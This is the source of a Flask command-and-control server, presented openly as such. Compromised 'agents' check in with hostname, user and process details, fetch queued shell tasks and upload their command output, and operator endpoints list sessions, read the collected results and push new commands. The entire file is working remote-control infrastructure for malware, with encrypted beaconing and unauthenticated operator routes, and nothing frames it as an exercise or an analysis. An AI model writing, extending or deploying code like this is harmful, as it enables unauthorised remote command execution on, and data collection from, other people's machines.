#!/usr/bin/env python3
"""C2 server — Flask-based command-and-control endpoints."""

import sys
import json
import logging
from datetime import datetime
from flask import Flask, request, jsonify
from shared.protocol import decrypt_data, encrypt_data  # noqa: F401

try:
    from store import Store, MAX_RESULTS_PER_AGENT
except ImportError:  # when launched as `python -m server.base` from repo root
    from server.store import Store, MAX_RESULTS_PER_AGENT

log = logging.getLogger("server")

app = Flask(__name__)

# Persistent state: sessions, task queues and results (JSON-backed).
# See server/store.py for the on-disk layout.
store = Store()


def _decrypt_payload(encrypted_data: str):
    """Safely decrypt and parse an inbound payload.

    Returns (success: bool, parsed: dict, error_msg: str | None).
    """
    if not encrypted_data:
        return True, {}, "missing encrypted data"

    try:
        decrypted = decrypt_data(encrypted_data)
        parsed    = json.loads(decrypted)
        return True, parsed, None
    except Exception as exc:
        log.error("Decryption error: %s", exc)
        return False, {}, str(exc)


# ── Route: /api/status (agent beacon) ────────────────────────────

@app.route('/api/status', methods=['POST'])
def status():
    """Agent check-in endpoint. Returns the next queued task (if any)."""
    encrypted = request.json.get('data') if request.is_json else None

    ok, parsed, err = _decrypt_payload(encrypted)
    if not ok:
        return jsonify({"error": f"decryption failed: {err}"}), 400

    agent_id      = parsed.get('id')
    next_task     = None

    if agent_id:
        now     = datetime.now().isoformat(timespec="seconds")
        session = store.sessions.get(agent_id)
        if session is None:
            session = {
                "first_seen": now,
                "last_seen":  now,
                "beacons":    0,
                "meta":       parsed.get("meta") or {},
            }
            store.sessions[agent_id] = session
            log.info("New agent checked in: %s (%s)",
                     agent_id, session["meta"].get("hostname", "?"))
        else:
            session["last_seen"] = now
            session["meta"]      = parsed.get("meta") or session["meta"]
        session["beacons"] += 1

    # Pop the next task for this agent (FIFO)
    if agent_id and store.task_queue.get(agent_id):
        next_task = store.task_queue[agent_id].pop(0)

    if agent_id:
        store.save()

    response = {"task": next_task} if next_task else {"task": None}
    encrypted_response = encrypt_data(json.dumps(response))
    return jsonify({"payload": encrypted_response})


# ── Route: /api/upload (result submission) ────────────────────────

@app.route('/api/upload', methods=['POST'])
def upload():
    """Agent posts execution results back to the server."""
    encrypted = request.json.get('data') if request.is_json else None

    ok, parsed, err = _decrypt_payload(encrypted)
    if not ok:
        return jsonify({"error": f"decryption failed: {err}"}), 400

    agent_id = parsed.get('id', '<unknown>')
    output   = parsed.get('output', '')
    log.info("Result from %s: %s", agent_id, output[:120])

    store.record_result(agent_id, output)
    store.save()

    return jsonify({"status": "received"})


# ── Route: /api/sessions (operator session listing) ───────────────

@app.route('/api/sessions', methods=['GET'])
def sessions():
    """Operator-facing endpoint listing all known agent sessions."""
    result = []
    for agent_id, s in store.sessions.items():
        result.append({
            "id":         agent_id,
            "hostname":   s["meta"].get("hostname", "?"),
            "platform":   s["meta"].get("platform", "?"),
            "user":       s["meta"].get("user", "?"),
            "pid":        s["meta"].get("pid", "?"),
            "first_seen": s["first_seen"],
            "last_seen":  s["last_seen"],
            "beacons":    s["beacons"],
            "pending":    len(store.task_queue.get(agent_id, [])),
        })
    # Most recently seen first
    result.sort(key=lambda r: r["last_seen"], reverse=True)
    return jsonify({"agents": result, "count": len(result)})


# ── Route: /api/results (operator result retrieval) ───────────────

@app.route('/api/results', methods=['GET'])
def results():
    """Operator-facing endpoint returning stored execution results.

    Optional query params:
        id      — filter by agent ID (default: all agents)
        limit   — max results per agent (default: 20, newest last)
    """
    agent_filter = request.args.get("id")
    try:
        limit = int(request.args.get("limit", 20))
    except ValueError:
        return jsonify({"error": "limit must be an integer"}), 400
    limit = max(1, min(limit, MAX_RESULTS_PER_AGENT))

    # An agent may have results but no live session, so list the union.
    if agent_filter:
        if agent_filter not in store.sessions and agent_filter not in store.results:
            return jsonify({"error": f"unknown agent '{agent_filter}' "
                                     f"— check /api/sessions"}), 404
        agents = [agent_filter]
    else:
        agents = sorted(set(store.sessions) | set(store.results))

    out = {}
    for agent_id in agents:
        history = store.results.get(agent_id, [])
        out[agent_id] = history[-limit:]

    return jsonify({"results": out})


# ── Route: /api/push (operator task queue) ────────────────────────

@app.route('/api/push', methods=['POST'])
def push():
    """Operator-facing endpoint to enqueue tasks for an agent."""
    data = request.json or {}

    agent_id    = data.get('id')
    raw_command = data.get('command')

    if not agent_id:
        return jsonify({"error": "missing agent ID"}), 400

    if agent_id not in store.sessions:
        return jsonify({"error": f"unknown agent '{agent_id}' "
                                 f"— check /api/sessions"}), 404

    # Auto-wrap bare string commands into a shell task
    if isinstance(raw_command, dict):
        task_data = raw_command
    elif isinstance(raw_command, str) and raw_command.strip():
        task_data = {"type": "shell", "command": raw_command}
    else:
        return jsonify({"error": "missing command"}), 400

    store.task_queue.setdefault(agent_id, []).append(task_data)
    store.save()

    return jsonify({"status": "task queued"})


# ── Entry point ───────────────────────────────────────────────────

if __name__ == "__main__":
    logging.basicConfig(level=logging.INFO,
                        format="[%(levelname)s] %(message)s")

    store.load()
    log.info("C2 server running on 0.0.0.0:5000 (store: %s)", store.path)
    app.run(host="0.0.0.0", port=5000)
